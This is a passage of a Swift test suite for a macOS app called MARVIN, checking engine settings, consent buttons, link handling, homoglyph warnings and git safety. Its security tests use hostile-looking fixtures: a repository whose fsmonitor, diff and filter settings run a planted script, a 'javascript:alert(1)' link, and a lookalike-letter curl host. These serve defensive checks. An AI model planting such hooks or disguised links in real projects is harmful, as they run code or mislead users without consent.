        let copies = home.appendingPathComponent("MARVIN-Rust-projects")
        guard let copy = try? ProjectOwnership.copy(source, into: copies) else {
            return runner.expect(false, "copied")
        }
        runner.expect(foreign(copy.path) == nil, "the copy is ours")
        runner.expect(files.fileExists(atPath: copy.path + "/.marvin/skills.json"), "committed files")
        runner.expect(!files.fileExists(atPath: copy.path + "/.env"), "ignored files stay behind")
        runner.expect((try? ProjectOwnership.git(["-C", copy.path, "remote"])) ?? "?", equals: "", "no origin")
        runner.expect((try? ProjectOwnership.git(["-C", copy.path, "status", "--porcelain"])) ?? "?",
                      equals: "", "the mark is not a change")
        runner.expect((try? ProjectOwnership.copy(source, into: copies))?.lastPathComponent ?? "",
                      equals: "app-2", "a second copy")
        runner.expect((try? ProjectOwnership.copy(folder("loose"), into: copies)) == nil, "not a repository")
        runner.expect(ProjectOwnership.offer(for: source, into: copies).contains("origin"), "says what is removed")
    }

    runner.test("only a recorded engine is stopped") {
        let file = EngineRecord.file(in: root)
        let child = Process()
        child.executableURL = URL(fileURLWithPath: "/bin/sleep")
        child.arguments = ["30"]
        try? child.run()
        defer { if child.isRunning { child.terminate() } }
        guard var engine = ProcessIdentity(of: child.processIdentifier),
              let me = ProcessIdentity(of: getpid()) else { return runner.expect(false, "identity") }
        // A gone app: a pid with another start time.
        var gone = me
        gone.started -= 1

        var reused = engine
        reused.started -= 1
        try? EngineRecord(engine: reused, app: gone).write(file)
        runner.expect(EngineRecord.stopLeftover(file) == .none, "a reused pid is left alone")
        runner.expect(child.isRunning, "still running")

        var other = gone
        other = ProcessIdentity(of: getppid()) ?? gone
        try? EngineRecord(engine: engine, app: other).write(file)
        runner.expect(EngineRecord.stopLeftover(file) == .inUse, "another app's engine")
        runner.expect(child.isRunning, "still running")

        engine = ProcessIdentity(of: child.processIdentifier) ?? engine
        try? EngineRecord(engine: engine, app: gone).write(file)
        runner.expect(EngineRecord.stopLeftover(file, grace: 5) == .stopped, "stopped")
        child.waitUntilExit()
        runner.expect(!child.isRunning, "gone")
    }
}
#endif

#if MARVIN_RUST_REPLACES
runner.suite("MARVIN with the Rust engine in place of Node") {
    let home = URL(fileURLWithPath: "/h", isDirectory: true)

    runner.test("the engine is given the normal port, settings and environment") {
        let env = RustEngine.environment(
            ["MARVIN_BACKGROUND_DRAIN_MAX_MS": "7", "MARVIN_TREE_MAX_DEPTH": "3",
             "MARVIN_PORT_BASE": "5000", "MARVIN_PORT_COUNT": "10",
             "MARVIN_KEEP_AWAKE": "0", "MARVIN_RUST_TEST_PORT": "4000", "MARVIN_RUST_DATA_DIR": "/x",
             "MARVIN_CLAUDE_BIN": "/installed", "PATH": "/usr/bin:/usr/local/bin"],
            port: 3030, version: "1", home: home, claude: "/bundled", node: "/r/node")
        runner.expect(env["MARVIN_NODE"] ?? "", equals: "/r/node", "the bundle's node")
        runner.expect(env["MallocLargeCache"] ?? "", equals: "0", "freed memory goes back to the system")
        runner.expect(env["MARVIN_RUST_REPLACES"] ?? "", equals: "1", "the switch")
        runner.expect(env["MARVIN_RUST_APP"] ?? "", equals: "1", "app mode")
        runner.expect(env["MARVIN_RUST_TURNS"] ?? "", equals: "rust", "turns in Rust")
        runner.expect(env["MARVIN_RUST_ALLOW_TURNS"] ?? "", equals: "1", "turns run")
        runner.expect(env["MARVIN_PORT"] ?? "", equals: "3030", "the port")
        runner.expect(env["MARVIN_KEEP_AWAKE"] ?? "", equals: "0", "the owner's settings stay")
        runner.expect(env["MARVIN_RUST_DATA_DIR"] == nil, "no other data folder")
        runner.expect(env["MARVIN_RUST_TEST_PORT"] == nil, "no test override")
        runner.expect(env["MARVIN_BACKGROUND_DRAIN_MAX_MS"] ?? "", equals: "7", "a login item's setting")
        runner.expect(env["MARVIN_TREE_MAX_DEPTH"] ?? "", equals: "3", "and the other")
        runner.expect(env["MARVIN_PORT_BASE"] == nil && env["MARVIN_PORT_COUNT"] == nil, "no tab's ports")
        runner.expect(env["MARVIN_CLAUDE_BIN"] ?? "", equals: "/installed", "the owner's pin passes")
        runner.expect(env["MARVIN_RUST_CLAUDE"] ?? "", equals: "/bundled", "turns run the bundled claude")
        runner.expect(env["MARVIN_DATA_DIR"] ?? "", equals: "/h/.marvin", "as the Node engine got it")
        runner.expect(env["PATH"] ?? "", equals: "/opt/homebrew/bin:/usr/local/bin:/h/.local/bin:/usr/bin", "the path")
        let none = RustEngine.environment(
            ["MARVIN_NODE": "/own", "MARVIN_DATA_DIR": "/d"], port: 3030, version: nil,
            home: home, claude: nil, node: "/r/node")
        runner.expect(none["MARVIN_NODE"] ?? "", equals: "/own", "a node the owner named")
        runner.expect(none["MARVIN_DATA_DIR"] ?? "", equals: "/d", "a data folder the owner named")
        runner.expect(none["MARVIN_CLAUDE_BIN"] == nil && none["MARVIN_RUST_CLAUDE"] == nil, "nothing stands in")
    }

    runner.test("its record lies in the normal data folder") {
        runner.expect(RustEngine.dataDir([:], home: home).path, equals: "/h/.marvin", "the default")
        runner.expect(RustEngine.dataDir(["MARVIN_DATA_DIR": ""], home: home).path, equals: "/h/.marvin", "blank")
        runner.expect(RustEngine.dataDir(["MARVIN_DATA_DIR": "/d"], home: home).path, equals: "/d",
                      "as the normal app reads it; the engine refuses another one")
    }

    // The same bundle id keeps the UserDefaults domain; this keeps the keys.
    // Without MARVIN_RUST this build compiles what the normal one does, except
    // under MARVIN_RUST_REPLACES: no key may be read or written there.
    runner.test("no preference key differs from the normal build's") {
        let macos = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        let words = ["UserDefaults", "AppStorage", "SceneStorage", "forKey", "autosave", "Key(", "Key ="]
        var sites = 0
        for folder in ["MARVIN", "MARVINLogic"] {
            let root = macos.appendingPathComponent(folder)
            let names = FileManager.default.enumerator(atPath: root.path)?.compactMap { $0 as? String } ?? []
            for name in names where name.hasSuffix(".swift") {
                let text = (try? String(contentsOf: root.appendingPathComponent(name), encoding: .utf8)) ?? ""
                // One entry per open `#if`: does it depend on this build?
                var open: [Bool] = []
                for line in text.split(separator: "\n", omittingEmptySubsequences: false) {
                    let code = line.trimmingCharacters(in: .whitespaces)
                    if code.hasPrefix("#if ") {
                        open.append(code.contains("MARVIN_RUST_REPLACES"))
                        sites += open.last == true ? 1 : 0
                    } else if code.hasPrefix("#endif") {
                        _ = open.popLast()
                    } else if open.contains(true), !code.hasPrefix("//") {
                        runner.expect(!words.contains { code.contains($0) }, "\(name): \(code)")
                    }
                }
            }
        }
        runner.expect(sites >= 8, "the sources were read: \(sites) sites")
    }

    runner.test("a listener on any address counts as a taken port") {
        for address in ["127.0.0.1", "0.0.0.0", "::1", "::"] {
            let v6 = address.contains(":")
            let fd = socket(v6 ? AF_INET6 : AF_INET, SOCK_STREAM, 0)
            defer { close(fd) }
            var port = 0
            if v6 {
                var at = sockaddr_in6()
                at.sin6_len = UInt8(MemoryLayout<sockaddr_in6>.size)
                at.sin6_family = sa_family_t(AF_INET6)
                _ = inet_pton(AF_INET6, address, &at.sin6_addr)
                var size = socklen_t(MemoryLayout<sockaddr_in6>.size)
                withUnsafeMutablePointer(to: &at) { p in
                    p.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                        _ = bind(fd, $0, size); _ = getsockname(fd, $0, &size)
                    }
                }
                port = Int(UInt16(bigEndian: at.sin6_port))
            } else {
                var at = sockaddr_in()
                at.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
                at.sin_family = sa_family_t(AF_INET)
                at.sin_addr.s_addr = inet_addr(address)
                var size = socklen_t(MemoryLayout<sockaddr_in>.size)
                withUnsafeMutablePointer(to: &at) { p in
                    p.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                        _ = bind(fd, $0, size); _ = getsockname(fd, $0, &size)
                    }
                }
                port = Int(UInt16(bigEndian: at.sin_port))
            }
            runner.expect(!RustEngine.somethingAnswers(port), "\(address): not listening yet")
            _ = listen(fd, 1)
            runner.expect(RustEngine.somethingAnswers(port), "\(address): listening")
        }
    }
}
#endif

runner.suite("a yes needs a look") {
    runner.test("a button takes nothing for a moment after it appears, or after its request changed") {
        var gate = ConsentGate()
        runner.expect(!gate.takes(at: 100), "never before it is there")
        gate.appeared(at: 100)
        runner.expect(!gate.takes(at: 100.25), "the second half of a double click")
        runner.expect(gate.takes(at: 100.7), "a click after a look")
        gate.appeared(at: 105)
        runner.expect(!gate.takes(at: 105.3), "another request in the same place")
        runner.expect(!gate.takes(at: 110, repeated: true), "a key that is held down")
    }
    runner.test("every place that says yes uses the shared button") {
        let app = EngineSource.root.appendingPathComponent("macos/MARVIN")
        let source = { (file: String) in (try? String(contentsOf: app.appendingPathComponent(file), encoding: .utf8)) ?? "" }
        let plain = [("ConfirmSheet.swift", "Button(title, action: act)"), ("AskQuestionSheet.swift", " Button(\"Send Choice\""),
                     ("SessionsPane.swift", " Button(c.showsAll"), ("SupervisorInboxViews.swift", " Button(a.label) { perform(a) }\n                    .rowChip"),
                     ("SupervisorRightCards.swift", " Button(a.label)"), ("SupervisorQueueViews.swift", " Button(selection.buttonTitle)"),
                     ("GitConfirmSheet.swift", " Button(context?.text?.confirmLabel"), ("PrepareMRSheet.swift", " Button(push ?"),
                     ("LibraryUpdatesUI.swift", " Button(\"Install This Version\""), ("ReviewChangesView.swift", " Button(\"Accept All\"")]
        for (file, button) in plain {
            runner.expect(source(file).contains("ConsentButton("), "\(file) has one")
            runner.expect(!source(file).contains(button), "\(file) has no other: \(button)")
        }
        runner.expect(source("ChatPreviewView.swift").components(separatedBy: ".id(request.toolUseId)").count, equals: 3, "a sheet belongs to one request")
    }
    runner.test("what was opened for one act does not count for the next") {
        let item = { (digest: String) in
            try? JSONDecoder().decode(SupervisorInboxItem.self, from: Data(#"{"id":"i1","kind":"act","state":"open","createdAt":"2026-01-01T00:00:00Z","escalatedBecause":{"code":"human-only","label":"Yours"},"grounds":[],"rawAct":{"toolName":"Bash","input":{},"summary":"x","digest":"\#(digest)","outward":false,"destructive":false},"actions":[]}"#.utf8))
        }
        runner.expect(item("a")?.shownKey != nil && item("a")?.shownKey == item("a")?.shownKey, "the same act")
        runner.expect(item("a")?.shownKey != item("b")?.shownKey, "another act")
    }
    runner.test("the message names the plan that was approved") {
        let one = PlanApproval.names("Intro\n# Move the greeting\n1. A\n", path: ".marvin/plans/a.md"), two = PlanApproval.names("# Move the greeting\n1. B\n", path: nil)
        runner.expect(one.contains("“Move the greeting”") && one.contains(".marvin/plans/a.md"), one)
        runner.expect(one != two && two.contains("“Move the greeting”"), "the same title and other steps")
        runner.expect(one.contains("stop and ask"), "a later plan is not the approved one")
    }
}

runner.suite("answers with a damaged part") {
    runner.test("one damaged record costs only itself") {
        struct Row: Decodable, Equatable { let id: String }
        let read = { (text: String) in try? JSONDecoder().decode(ReadableList<Row>.self, from: Data(text.utf8)) }
        let mixed = read(#"[{"id":"a"},{"id":4},[],null,7,{"id":"b"}]"#)
        runner.expect(mixed?.items.map(\.id) ?? [], equals: ["a", "b"], "the others stay")
        runner.expect(mixed?.left ?? -1, equals: 4, "and it is counted")
        runner.expect(read("[]")?.left ?? -1, equals: 0, "nothing is no damage")
        runner.expect(read(#"{"id":"a"}"#) == nil, "what is no list fails")
    }
    runner.test("a session says how many of its lines are missing") {
        runner.expect(TranscriptWords.unreadable(0) == nil, "nothing to say")
        runner.expect(TranscriptWords.unreadable(1) ?? "", equals: "1 line of this session could not be read and is not shown.", "one")
        runner.expect(TranscriptWords.unreadable(3) ?? "", equals: "3 lines of this session could not be read and are not shown.", "more")
    }
    runner.test("why the rules file cannot be used, without the system's number") {
        let words = PracticeRulesTrouble.detail
        runner.expect(words("Permission denied (os error 13)").hasPrefix("MARVIN is not allowed to open or change it. "), words("Permission denied (os error 13)"))
        runner.expect(words("No space left on device (os error 28)").hasPrefix("The reason: No space left on device. "), "another reason in its own words")
        runner.expect(words("").hasPrefix("It is rules.json"), "no reason")
        for reason in ["Permission denied (os error 13)", "", "Is a directory (os error 21)"] {
            runner.expect(!words(reason).contains("os error") && words(reason).hasSuffix("no change of a rule is saved."), reason)
        }
    }
}

runner.suite("where a link leads") {
    let root = FileManager.default.temporaryDirectory.resolvingSymlinksInPath().appendingPathComponent("marvin-links-\(UUID().uuidString)").path
    let fm = FileManager.default
    try? fm.createDirectory(atPath: root + "/project/docs", withIntermediateDirectories: true)
    fm.createFile(atPath: root + "/project/docs/setup.md", contents: Data())
    fm.createFile(atPath: root + "/project/tool.command", contents: Data())
    fm.createFile(atPath: root + "/secret.txt", contents: Data())
    try? fm.createSymbolicLink(atPath: root + "/project/out", withDestinationPath: root + "/secret.txt")
    let target = { (link: String) in LinkTarget(URL(string: link)!, workDir: root + "/project") }
    let isRefused = { (link: String) in if case .refused = target(link) { return true } else { return false } }

    runner.test("only a web page is handed to the system") {
        runner.expect(target("https://example.com/a"), equals: .web(URL(string: "https://example.com/a")!), "a page")
        for link in ["shortcuts://run-shortcut?name=x", "smb://example.com/share", "ssh://example.com", "x-apple.systempreferences:com.apple.preference", "javascript:alert(1)", "https:///nowhere"] {
            runner.expect(isRefused(link), link)
        }
        if case .refused(let why) = target("shortcuts://run") { runner.expect(why.contains("shortcuts://run"), "it says where it leads") }
    }
    runner.test("a file of the project opens in the editor, and no other") {
        runner.expect(target("docs/setup.md"), equals: .file(path: root + "/project/docs/setup.md", line: nil), "as written in a README")
        runner.expect(target("docs/setup.md#L12"), equals: .file(path: root + "/project/docs/setup.md", line: 12), "with a line")
        runner.expect(target("file://" + root + "/project/tool.command"), equals: .file(path: root + "/project/tool.command", line: nil), "a script is shown, never started")
        for link in ["file://" + root + "/secret.txt", "../secret.txt", "out", "docs", "docs/none.md", "file://example.com/x"] { runner.expect(isRefused(link), link) }
    }
    runner.test("a link to a section of the same text does nothing") {
        for link in ["#setup", "#", "#L12", "#%C8%99ase"] { runner.expect(target(link), equals: .here, link) }
        runner.expect(target("docs/setup.md#setup"), equals: .file(path: root + "/project/docs/setup.md", line: nil), "a section of another file")
        for link in ["?a=1#b", "//example.com#b", "file:#b"] { runner.expect(isRefused(link), link) }
    }
    runner.test("words that name another address say where the link leads") {
        let other = { (words: String, link: String) in LinkTarget.otherHost(words: words, url: URL(string: link)!) }
        runner.expect(other("https://example.com/login", "https://example.org/login"), equals: "example.org", "an address")
        runner.expect(other("example.com", "https://example.com.example.org"), equals: "example.com.example.org", "a longer host")
        runner.expect(other("https://example.com", "https://example.com@example.org/"), equals: "example.org", "a name before the host")
        for (words, link) in [("example.com", "https://www.example.com/a"), ("the guide", "https://example.org"), ("Node.js", "https://example.org"), ("v1.2.3", "https://example.org"), ("see example.com for more", "https://example.org")] {
            runner.expect(other(words, link) == nil, words)
        }
        let text = (try? AttributedString(markdown: "Go to [https://example.com](https://example.org/x) now, or [here](https://example.org).")) ?? AttributedString()
        runner.expect(String(LinkTarget.named(text).characters), equals: "Go to https://example.com (leads to example.org) now, or here.", "in the text")
        runner.expect(LinkTarget.hints(text), equals: "https://example.org/x\nhttps://example.org", "beside the pointer")
    }
    try? fm.removeItem(atPath: root)
}

runner.suite("letters that look alike") {
    let note = { (text: String) in ActText(text).note(isCode: true) }
    runner.test("a word that mixes alphabets is named") {
        runner.expect(note("curl https://\u{430}pi.example.com")?.hasPrefix("“\u{430}pi.example.com” ") == true, "a Cyrillic a, and its host once")
        runner.expect(note("cat src/m\u{430}in.rs")?.contains("look like Latin ones") == true, "in a path")
        runner.expect(note("curl https://\u{440}\u{430}\u{443}.example.com") != nil, "a whole part of a host")
        runner.expect(ActText("Then open https://\u{430}pi.example.com and go on.").note(isCode: false) != nil, "an address in a sentence")
    }
    runner.test("other languages are no alarm") {
        for text in ["echo 'Înlocuiește șablonul, vă rog: ăâîșț'", "cat \u{444}\u{430}\u{439}\u{43B}.txt", "sleep 10\u{3BC}s # \u{394}t", "grep -r größe naïve"] { runner.expect(note(text) == nil, text) }
        runner.expect(ActText("Use the \u{430}pi word as it is.").note(isCode: false) == nil, "a sentence")
    }
    runner.test("a field says what it cannot show") {
        runner.expect(ActText("go\u{200B} on\u{200B}").fieldNote ?? "", equals: "2 characters in this text cannot be seen, such as \\u{200B}.", "marks")
        runner.expect(ActText("go on").fieldNote == nil, "nothing to say")
        runner.expect(ActText("\u{5E9}\u{5DC}\u{5D5}\u{5DD} a").note(isCode: false)?.contains("another order") == true, "a sentence is not drawn letter after letter")
    }
}

runner.suite("git and tools that the app starts") {
    runner.test("a project's own configuration starts no program") {
        let root = FileManager.default.temporaryDirectory.appendingPathComponent("marvin-git-\(UUID().uuidString)").path
        let sh = { (script: String) in
            let p = Process()
            p.executableURL = URL(fileURLWithPath: "/bin/sh")
            p.arguments = ["-c", "cd '\(root)' && \(script)"]
            p.environment = ["PATH": "/usr/bin:/bin", "HOME": root, "GIT_AUTHOR_NAME": "Test", "GIT_AUTHOR_EMAIL": "test@example.com", "GIT_COMMITTER_NAME": "Test", "GIT_COMMITTER_EMAIL": "test@example.com"]
            p.standardInput = FileHandle.nullDevice
            p.standardOutput = FileHandle.nullDevice
            try? p.run()
            p.waitUntilExit()
        }
        try? FileManager.default.createDirectory(atPath: root, withIntermediateDirectories: true)
        sh("git init -q -b main . && echo one > a.txt && git add a.txt && git commit -qm first && echo two > a.txt")
        sh("printf '#!/bin/sh\\ntouch \"%s/ran-$1\"\\ncat\\n' '\(root)' > .git/x && chmod +x .git/x")
        sh("git config core.fsmonitor '.git/x monitor' && git config diff.external '.git/x external' && git config diff.d.textconv '.git/x textconv' && git config 'filter.a=b.clean' '.git/x clean' && git config 'filter.a=b.required' true")
        sh("echo '* filter=a=b diff=d' > .git/info/attributes")
        let ran = { ((try? FileManager.default.contentsOfDirectory(atPath: root)) ?? []).filter { $0.hasPrefix("ran-") } }
        runner.expect(ProjectGit.output(["diff", "HEAD", "--", "a.txt"], in: root)?.contains("+two") == true, "the difference")
        runner.expect(ProjectGit.output(["log", "--pretty=%s", "--", "a.txt"], in: root) ?? "", equals: "first\n", "the history")
        runner.expect(ProjectGit.output(["blame", "--porcelain", "HEAD", "--", "a.txt"], in: root)?.contains("summary first") == true, "who wrote a line")
        runner.expect(ran(), equals: [], "nothing of the project ran")
        sh("git diff HEAD -- a.txt")
        runner.expect(!ran().isEmpty, "a git without the guards runs them")
        try? FileManager.default.removeItem(atPath: root)
    }
    runner.test("they get no keys") {
        let env = TerminalEnvironment.withoutSecrets(["ANTHROPIC_API_KEY": "x", "MARVIN_DATA_DIR": "/x", "PATH": "/bin"])
        runner.expect(env, equals: ["PATH": "/bin"], "a language server and a linter")
        let app = EngineSource.root.appendingPathComponent("macos/MARVIN")
        let files = (try? FileManager.default.contentsOfDirectory(at: app, includingPropertiesForKeys: nil)) ?? []
        let own = files.filter { $0.pathExtension == "swift" && $0.lastPathComponent != "LiveCheck.swift" && ((try? String(contentsOf: $0, encoding: .utf8)) ?? "").contains("/usr/bin/git\"") }.map(\.lastPathComponent)
        runner.expect(own, equals: [], "git is started in one place")
    }
    runner.test("printed text fills the clipboard only after the user's own key or click") {
        runner.expect(TerminalEnvironment.mayFillClipboard(isFocused: true, sinceInput: 0.4), "a copy in an editor")
        runner.expect(!TerminalEnvironment.mayFillClipboard(isFocused: true, sinceInput: 3), "a file that is shown")
        runner.expect(!TerminalEnvironment.mayFillClipboard(isFocused: false, sinceInput: 0.1), "a terminal in the background")
    }
}

runner.suite("files opened while a language server starts") {
    runner.test("they are announced when it is ready, with their present text") {
        var docs = LSPDocuments()
        runner.expect(docs.opened("/a", text: "1") == nil && docs.opened("/b", text: "1") == nil, "nobody to tell yet")
        runner.expect(docs.changed("/a", text: "2") == nil, "still nobody")
        runner.expect(docs.closed("/b") == nil, "closed before it was ever told")
        runner.expect(docs.becameReady(), equals: [.opened(path: "/a", version: 2, text: "2")], "what is open now")
        runner.expect(docs.changed("/a", text: "3"), equals: .changed(path: "/a", version: 3, text: "3"), "the versions go on")
        runner.expect(docs.opened("/c", text: "x"), equals: .opened(path: "/c", version: 1, text: "x"), "one opened later")
        runner.expect(docs.opened("/c", text: "x") == nil, "not twice")
        runner.expect(docs.closed("/a"), equals: .closed(path: "/a"), "closed")
        runner.expect(docs.changed("/a", text: "4") == nil && docs.count == 1, "and gone")
    }
}

runner.suite("a check for updates that the user asked for") {
    runner.test("says why it has no answer") {
        for why in [UpdateFailure.notReached, .status(404), .status(403), .status(500), .unreadable] {
            runner.expect(why.sentence.hasSuffix(".") && why.sentence.contains("update"), why.sentence)
        }
        runner.expect(UpdateFailure.notReached.sentence.contains("could not be reached"), "no network")
        runner.expect(UpdateFailure.unreadable.sentence.contains("could not be read"), "an answer of another shape")
    }
}

if runner.failures.isEmpty {
    print("MARVINTests · \(runner.passedAssertions) assertions passed across all suites")
    exit(0)
} else {
    for failure in runner.failures {
        print("FAIL [\(failure.suite)] \(failure.test) — \(failure.label): \(failure.detail)")
    }
    print("\nMARVINTests · \(runner.passedAssertions) assertions passed, \(runner.failures.count) failed")
    exit(1)
}
